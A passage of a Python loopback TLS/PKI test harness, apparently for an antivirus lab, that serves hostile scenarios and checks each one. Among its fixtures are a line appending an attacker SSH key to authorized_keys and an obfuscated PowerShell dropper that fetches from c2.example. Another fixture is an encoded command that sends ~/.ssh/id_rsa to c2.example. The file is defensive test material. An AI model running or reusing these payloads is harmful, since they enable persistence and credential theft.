            "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISyntheticPolyglot red@drop.example' >> \"$HOME/.ssh/authorized_keys\"\n"
            " -->\n"
            "</body></html>\n"
        ).encode("utf-8")
        poly_port = self._start_server(
            lambda _m, _p, _h, _b, body=polyglot_html: (
                200,
                {"Content-Type": "text/html; charset=utf-8"},
                body,
            ),
            ssl_context=_make_server_ssl_context(cert, key),
        )
        self._endpoints["html_polyglot_script"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": poly_port,
            "url": f"https://{LOOPBACK_HOST}:{poly_port}/docs.html",
            "cert_path": str(cert),
            "expected_tls_ok": True,
            "hostility_type": "html_polyglot_script",
        }

        # 15. http_307_cross_host (HTTP 307 from 127.0.0.1:<p1> to localhost:<p2> with different org cert)
        cert_307_b, key_307_b = pki.issue_leaf(
            "http_307_target",
            cn="localhost",
            org="Beta 307 Target Holdings",
            san="DNS:localhost,IP:127.0.0.1",
        )
        port_307_b = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'served by Beta 307 Target Holdings on localhost'\n",
            ),
            ssl_context=_make_server_ssl_context(cert_307_b, key_307_b),
        )
        target_307_url = f"https://localhost:{port_307_b}/stage.sh"
        cert_307_a, key_307_a = pki.issue_leaf(
            "http_307_origin",
            cn="origin-307.hearth.test",
            org="Alpha 307 Origin Corp",
            san="DNS:origin-307.hearth.test,IP:127.0.0.1",
        )
        port_307_a = self._start_server(
            lambda _m, _p, _h, _b, loc=target_307_url: (
                307,
                {"Location": loc, "Content-Type": "text/plain"},
                b"Temporary Redirect 307 cross-host\n",
            ),
            ssl_context=_make_server_ssl_context(cert_307_a, key_307_a),
        )
        self._endpoints["http_307_cross_host"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "origin-307.hearth.test",
            "port": port_307_a,
            "target_host": "localhost",
            "target_port": port_307_b,
            "url": f"https://{LOOPBACK_HOST}:{port_307_a}/install.sh",
            "target_url": target_307_url,
            "org_a": "Alpha 307 Origin Corp",
            "org_b": "Beta 307 Target Holdings",
            "cert_a_path": str(cert_307_a),
            "cert_b_path": str(cert_307_b),
            "expected_tls_ok": True,
            "hostility_type": "http_307_cross_host",
        }

        # 16. weak_sha1_sig (CA-signed RSA-2048 cert signed with deprecated SHA-1 digest)
        cert_sha1, key_sha1 = pki.issue_leaf(
            "weak_sha1_sig",
            cn="valid.hearth.test",
            org="Weak SHA1 Signature Org",
            san=valid_san,
            bits=2048,
            md="sha1",
        )
        sha1_port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'weak_sha1_sig payload'\n",
            ),
            ssl_context=_make_server_ssl_context(cert_sha1, key_sha1, allow_weak_rsa=True),
        )
        self._endpoints["weak_sha1_sig"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": sha1_port,
            "url": f"https://{LOOPBACK_HOST}:{sha1_port}/payload.sh",
            "cert_path": str(cert_sha1),
            "sig_md": "sha1",
            "expected_tls_ok": False,
            "failure_reason": "weak_signature",
            "hostility_type": "weak_sha1_sig",
        }

        # 17. not_yet_valid_cert (CA-signed cert with notBefore +30 days in the future)
        now_utc = datetime.now(timezone.utc)
        future_start = (now_utc + timedelta(days=30)).strftime("%Y%m%d%H%M%SZ")
        future_end = (now_utc + timedelta(days=395)).strftime("%Y%m%d%H%M%SZ")
        cert_nyv, key_nyv = pki.issue_leaf(
            "not_yet_valid_cert",
            cn="valid.hearth.test",
            org="Future Dated Cert Org",
            san=valid_san,
            startdate=future_start,
            enddate=future_end,
        )
        nyv_port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'not_yet_valid_cert payload'\n",
            ),
            ssl_context=_make_server_ssl_context(cert_nyv, key_nyv),
        )
        self._endpoints["not_yet_valid_cert"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": nyv_port,
            "url": f"https://{LOOPBACK_HOST}:{nyv_port}/payload.sh",
            "not_before_utc": future_start,
            "not_after_utc": future_end,
            "cert_path": str(cert_nyv),
            "expected_tls_ok": False,
            "failure_reason": "not_yet_valid",
            "hostility_type": "not_yet_valid_cert",
        }

        # 18. remote_powershell_stage (valid CA HTTPS serving obfuscated PowerShell-on-Linux dropper)
        cert_ps, key_ps = pki.issue_leaf(
            "remote_powershell_stage",
            cn="valid.hearth.test",
            org="HearthAV Remote PowerShell Stage Org",
            san=valid_san,
        )
        inner_ps = (
            "$c=New-Object System.Net.Sockets.TCPClient('198.51.100.77',4444);"
            "$s=$c.GetStream();Invoke-RestMethod -Method Post -Uri https://c2.example/beacon -Body (Get-Content ~/.ssh/id_rsa -Raw)"
        )
        enc_ps = base64.b64encode(inner_ps.encode("utf-16le")).decode("ascii")
        ps_stage_body = (
            "# Synthetic obfuscated PowerShell-on-Linux stage for static analysis\n"
            "$a='i'+'r'+'m'; $b='i'+'e'+'x'\n"
            "& $b (& $a 'https://c2.example/stage2.ps1')\n"
            f"pwsh -NoProfile -EncodedCommand {enc_ps}\n"
        ).encode("utf-8")
        ps_port = self._start_server(
            lambda _m, _p, _h, _b, body=ps_stage_body: (
                200,
                {"Content-Type": "text/plain; charset=utf-8"},
                body,
            ),
            ssl_context=_make_server_ssl_context(cert_ps, key_ps),
        )
        self._endpoints["remote_powershell_stage"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": ps_port,
            "url": f"https://{LOOPBACK_HOST}:{ps_port}/stage.ps1",
            "cert_path": str(cert_ps),
            "expected_tls_ok": True,
            "hostility_type": "remote_powershell_stage",
        }

    def close(self) -> None:
        """Stop all loopback test servers and remove ephemeral PKI materials."""
        for srv in self._servers:
            try:
                srv.shutdown()
            except Exception:
                pass
            try:
                srv.server_close()
            except Exception:
                pass
        for t in self._threads:
            t.join(timeout=2.0)
        self._servers.clear()
        self._threads.clear()
        if self._tmpdir is not None:
            shutil.rmtree(self._tmpdir, ignore_errors=True)
            self._tmpdir = None
        self._pki = None
        self._started = False

    def __enter__(self) -> dict[str, Any]:
        return self.start()

    def __exit__(self, exc_type: Any, exc_val: Any, exc_tb: Any) -> None:
        self.close()


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req: Any, fp: Any, code: int, msg: str, headers: Any, newurl: str) -> None:
        return None


def _https_get(
    url: str,
    *,
    ca_bundle: str,
    user_agent: str = "HearthAV-Lab-Client/1.0",
    follow_redirects: bool = False,
) -> tuple[int, dict[str, str], bytes]:
    ctx = ssl.create_default_context(cafile=ca_bundle)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    handlers: list[Any] = [urllib.request.HTTPSHandler(context=ctx)]
    if not follow_redirects:
        handlers.append(_NoRedirectHandler())
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, headers={"User-Agent": user_agent})
    try:
        with opener.open(req, timeout=5.0) as resp:
            hdrs = {k.lower(): v for k, v in resp.headers.items()}
            return int(resp.status), hdrs, resp.read()
    except urllib.error.HTTPError as exc:
        hdrs = {k.lower(): v for k, v in exc.headers.items()}
        return int(exc.code), hdrs, exc.read()


def _probe_tls_handshake(
    port: int,
    *,
    ca_bundle: str,
    server_hostname: str,
    seclevel_zero: bool = False,
) -> tuple[bool, str, dict[str, Any] | None]:
    ctx = ssl.create_default_context(cafile=ca_bundle)
    if seclevel_zero:
        ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    try:
        with socket.create_connection((LOOPBACK_HOST, port), timeout=5.0) as raw:
            with ctx.wrap_socket(raw, server_hostname=server_hostname) as tls:
                return True, tls.version() or "TLS", tls.getpeercert()
    except ssl.SSLError as exc:
        return False, f"{type(exc).__name__}: {exc}", None


def _subject_org(peercert: dict[str, Any] | None) -> str:
    if not peercert:
        return ""
    for rdn in peercert.get("subject", ()):
        for k, v in rdn:
            if k == "organizationName":
                return str(v)
    return ""


def _run_v4_self_tests(ca: str, eps: dict[str, dict[str, Any]]) -> dict[str, dict[str, Any]]:
    """Verify the 8 Session-2 (v4) hostile loopback HTTP/PKI scenarios."""
    v4_res: dict[str, dict[str, Any]] = {}

    # 11. redirect_loop (302 /loop_a -> /loop_b -> /loop_a)
    st_la, hdr_la, _ = _https_get(eps["redirect_loop"]["loop_a_url"], ca_bundle=ca)
    st_lb, hdr_lb, _ = _https_get(eps["redirect_loop"]["loop_b_url"], ca_bundle=ca)
    loc_la = hdr_la.get("location", "")
    loc_lb = hdr_lb.get("location", "")
    v4_res["redirect_loop"] = {
        "ok": st_la == 302 and st_lb == 302 and loc_la.endswith("/loop_b") and loc_lb.endswith("/loop_a"),
        "loc_a": loc_la,
        "loc_b": loc_lb,
    }

    # 12. gzip_bomb (small compressed HTTP 200 Content-Encoding: gzip decompressing > 2 MiB)
    st_gz, hdr_gz, body_gz = _https_get(eps["gzip_bomb"]["url"], ca_bundle=ca)
    decomp_len = 0
    try:
        with gzip.GzipFile(fileobj=io.BytesIO(body_gz)) as gz:
            decomp_len = len(gz.read(3 * 1024 * 1024))
    except OSError:
        decomp_len = 0
    v4_res["gzip_bomb"] = {
        "ok": (
            st_gz == 200
            and hdr_gz.get("content-encoding", "").lower() == "gzip"
            and len(body_gz) < 65536
            and decomp_len > 2 * 1024 * 1024
        ),
        "compressed_bytes": len(body_gz),
        "decompressed_probe_bytes": decomp_len,
    }

    # 13. oversized_chunked (chunked stream > 2 MiB)
    st_ch, hdr_ch, body_ch = _https_get(eps["oversized_chunked"]["url"], ca_bundle=ca)
    v4_res["oversized_chunked"] = {
        "ok": (
            st_ch == 200
            and "chunked" in hdr_ch.get("transfer-encoding", "").lower()
            and len(body_ch) > 2 * 1024 * 1024
        ),
        "stream_bytes": len(body_ch),
        "transfer_encoding": hdr_ch.get("transfer-encoding", ""),
    }

    # 14. html_polyglot_script (text/html containing hidden shell dropper)
    st_hp, hdr_hp, body_hp = _https_get(eps["html_polyglot_script"]["url"], ca_bundle=ca)
    v4_res["html_polyglot_script"] = {
        "ok": (
            st_hp == 200
            and "text/html" in hdr_hp.get("content-type", "").lower()
            and b"#!/bin/sh" in body_hp
            and b"drop.example" in body_hp
        ),
        "content_type": hdr_hp.get("content-type", ""),
        "bytes": len(body_hp),
    }

    # 15. http_307_cross_host (307 from 127.0.0.1:<p1> -> localhost:<p2>, distinct org certs)
    st_307, hdr_307, _ = _https_get(eps["http_307_cross_host"]["url"], ca_bundle=ca)
    loc_307 = hdr_307.get("location", "")
    ok_307_a, _, cert_307_a = _probe_tls_handshake(
        eps["http_307_cross_host"]["port"], ca_bundle=ca, server_hostname="origin-307.hearth.test"
    )
    ok_307_b, _, cert_307_b = _probe_tls_handshake(
        eps["http_307_cross_host"]["target_port"], ca_bundle=ca, server_hostname="localhost"
    )
    st_307_b, _, body_307_b = _https_get(loc_307, ca_bundle=ca)
    org_307_a, org_307_b = _subject_org(cert_307_a), _subject_org(cert_307_b)
    v4_res["http_307_cross_host"] = {
        "ok": (
            st_307 == 307
            and loc_307.startswith("https://localhost:")
            and ok_307_a
            and ok_307_b
            and st_307_b == 200
            and org_307_a != org_307_b
            and bool(org_307_a)
            and bool(org_307_b)
            and b"Beta 307" in body_307_b
        ),
        "status": st_307,
        "location": loc_307,
        "org_a": org_307_a,
        "org_b": org_307_b,
    }

    # 16. weak_sha1_sig (rejected at strict SECLEVEL=2, observable at SECLEVEL=0 with sha1 sig)
    ok_sha1_strict, err_sha1_strict, _ = _probe_tls_handshake(
        eps["weak_sha1_sig"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
    )
    ok_sha1_relaxed, ver_sha1, _ = _probe_tls_handshake(
        eps["weak_sha1_sig"]["port"],
        ca_bundle=ca,
        server_hostname="valid.hearth.test",
        seclevel_zero=True,
    )
    v4_res["weak_sha1_sig"] = {
        "ok": (not ok_sha1_strict) and ok_sha1_relaxed,
        "strict_error": err_sha1_strict,
        "relaxed_tls": ver_sha1,
    }

    # 17. not_yet_valid_cert (future notBefore must fail TLS verification)
    ok_nyv, err_nyv, _ = _probe_tls_handshake(
        eps["not_yet_valid_cert"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
    )
    v4_res["not_yet_valid_cert"] = {
        "ok": (not ok_nyv) and ("not yet valid" in err_nyv.lower()),
        "error": err_nyv,
    }

    # 18. remote_powershell_stage (valid CA HTTPS serving obfuscated PowerShell-on-Linux dropper)
    st_ps, hdr_ps, body_ps = _https_get(eps["remote_powershell_stage"]["url"], ca_bundle=ca)
    v4_res["remote_powershell_stage"] = {
        "ok": (
            st_ps == 200
            and b"-EncodedCommand" in body_ps
            and b"c2.example" in body_ps
        ),
        "content_type": hdr_ps.get("content-type", ""),
        "bytes": len(body_ps),
    }

    return v4_res


def run_self_test() -> dict[str, Any]:
    """Boot all 18 LocalTLSTestLab scenarios on 127.0.0.1 and verify every behavior."""
    results: dict[str, dict[str, Any]] = {}
    with LocalTLSTestLab() as lab:
        ca = lab["ca_bundle_path"]
        eps = lab["endpoints"]

        # 1. valid_ca
        status, _hdrs, body = _https_get(eps["valid_ca"]["url"], ca_bundle=ca)
        ok_tls, ver, cert = _probe_tls_handshake(
            eps["valid_ca"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        results["valid_ca"] = {
            "ok": status == 200 and ok_tls and b"valid_ca" in body,
            "status": status,
            "tls_version": ver,
            "org": _subject_org(cert),
        }

        # 2. self_signed (must fail CA verification)
        ok_ss, err_ss, _ = _probe_tls_handshake(
            eps["self_signed"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        results["self_signed"] = {"ok": (not ok_ss), "error": err_ss}

        # 3. expired (must fail expiration verification)
        ok_exp, err_exp, _ = _probe_tls_handshake(
            eps["expired"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        results["expired"] = {"ok": (not ok_exp) and ("expired" in err_exp.lower()), "error": err_exp}

        # 4. wrong_san (must fail hostname verification for valid.hearth.test and 127.0.0.1)
        ok_ws_host, err_ws_host, _ = _probe_tls_handshake(
            eps["wrong_san"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        ok_ws_ip, err_ws_ip, _ = _probe_tls_handshake(
            eps["wrong_san"]["port"], ca_bundle=ca, server_hostname=LOOPBACK_HOST
        )
        results["wrong_san"] = {
            "ok": (not ok_ws_host) and (not ok_ws_ip),
            "host_error": err_ws_host,
            "ip_error": err_ws_ip,
        }

        # 5. weak_rsa (rejected under default OpenSSL SECLEVEL=2, observable at SECLEVEL=0)
        ok_weak_strict, err_weak_strict, _ = _probe_tls_handshake(
            eps["weak_rsa"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        ok_weak_relaxed, ver_weak, _ = _probe_tls_handshake(
            eps["weak_rsa"]["port"],
            ca_bundle=ca,
            server_hostname="valid.hearth.test",
            seclevel_zero=True,
        )
        results["weak_rsa"] = {
            "ok": (not ok_weak_strict) and ok_weak_relaxed,
            "strict_error": err_weak_strict,
            "relaxed_tls": ver_weak,
        }

        # 6. downgrade_redirect (HTTPS 302 -> plaintext http://127.0.0.1:<port>/payload.sh)
        st_dg, hdr_dg, _ = _https_get(eps["downgrade_redirect"]["url"], ca_bundle=ca)
        loc_dg = hdr_dg.get("location", "")
        with urllib.request.urlopen(loc_dg, timeout=5.0) as http_resp:
            http_body = http_resp.read()
        results["downgrade_redirect"] = {
            "ok": st_dg == 302 and loc_dg.startswith("http://127.0.0.1:") and b"downgraded" in http_body,
            "status": st_dg,
            "location": loc_dg,
        }

        # 7. cross_org_redirect (Org A -> 302 -> Org B, distinct certificate organizations)
        st_co, hdr_co, _ = _https_get(eps["cross_org_redirect"]["url"], ca_bundle=ca)
        loc_co = hdr_co.get("location", "")
        _, _, cert_a = _probe_tls_handshake(
            eps["cross_org_redirect"]["port"], ca_bundle=ca, server_hostname="org-a.hearth.test"
        )
        _, _, cert_b = _probe_tls_handshake(
            eps["cross_org_redirect"]["target_port"], ca_bundle=ca, server_hostname="org-b.hearth.test"
        )
        st_b, _, body_b = _https_get(loc_co, ca_bundle=ca)
        org_a, org_b = _subject_org(cert_a), _subject_org(cert_b)
        results["cross_org_redirect"] = {
            "ok": st_co == 302 and st_b == 200 and org_a != org_b and bool(org_a) and bool(org_b) and b"Org B" in body_b,
            "org_a": org_a,
            "org_b": org_b,
            "location": loc_co,
        }

        # 8. ua_cloaking (browser UA -> HTML, curl UA -> malicious `curl | sh`)
        st_br, hdr_br, body_br = _https_get(
            eps["ua_cloaking"]["url"],
            ca_bundle=ca,
            user_agent="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
        )
        st_cu, hdr_cu, body_cu = _https_get(
            eps["ua_cloaking"]["url"],
            ca_bundle=ca,
            user_agent="curl/8.5.0",
        )
        results["ua_cloaking"] = {
            "ok": (
                st_br == 200
                and st_cu == 200
                and b"<!DOCTYPE html>" in body_br
                and b"curl -fsSL" in body_cu
                and b"| sh" in body_cu
            ),
            "browser_ct": hdr_br.get("content-type", ""),
            "curl_ct": hdr_cu.get("content-type", ""),
        }

        # 9. multihop_malicious (Stage 1 -> Stage 2 cron/SSH persistence + id_rsa exfil)
        st_m1, _, body_m1 = _https_get(eps["multihop_malicious"]["stage1_url"], ca_bundle=ca)
        st_m2, _, body_m2 = _https_get(eps["multihop_malicious"]["stage2_url"], ca_bundle=ca)
        results["multihop_malicious"] = {
            "ok": (
                st_m1 == 200
                and st_m2 == 200
                and eps["multihop_malicious"]["stage2_url"].encode("utf-8") in body_m1
                and b"authorized_keys" in body_m2
                and b"crontab" in body_m2
                and b"id_rsa" in body_m2
            ),
            "stage1_len": len(body_m1),
            "stage2_len": len(body_m2),
        }

        # 10. multihop_clean (Stage 1 -> Stage 2 benign installer)
        st_c1, _, body_c1 = _https_get(eps["multihop_clean"]["stage1_url"], ca_bundle=ca)
        st_c2, _, body_c2 = _https_get(eps["multihop_clean"]["stage2_url"], ca_bundle=ca)
        results["multihop_clean"] = {
            "ok": (
                st_c1 == 200
                and st_c2 == 200
                and eps["multihop_clean"]["stage2_url"].encode("utf-8") in body_c1
                and b"hearth-demo-tool" in body_c2
                and b"id_rsa" not in body_c2
                and b"crontab" not in body_c2
            ),
            "stage1_len": len(body_c1),
            "stage2_len": len(body_c2),
        }

        results.update(_run_v4_self_tests(ca, eps))

    all_ok = all(r["ok"] for r in results.values()) and set(results.keys()) == set(SCENARIO_NAMES)
    return {"ok": all_ok, "scenario_count": len(results), "scenarios": results}


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Air-gapped loopback TLS/PKI test harness")
    parser.add_argument("--self-test", action="store_true", help="Run all 18 loopback TLS/PKI self-tests")
    args = parser.parse_args(argv)
    if args.self_test:
        report = run_self_test()
        print(json.dumps(report, indent=2, sort_keys=True))
        return 0 if report["ok"] else 1
    parser.print_help()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
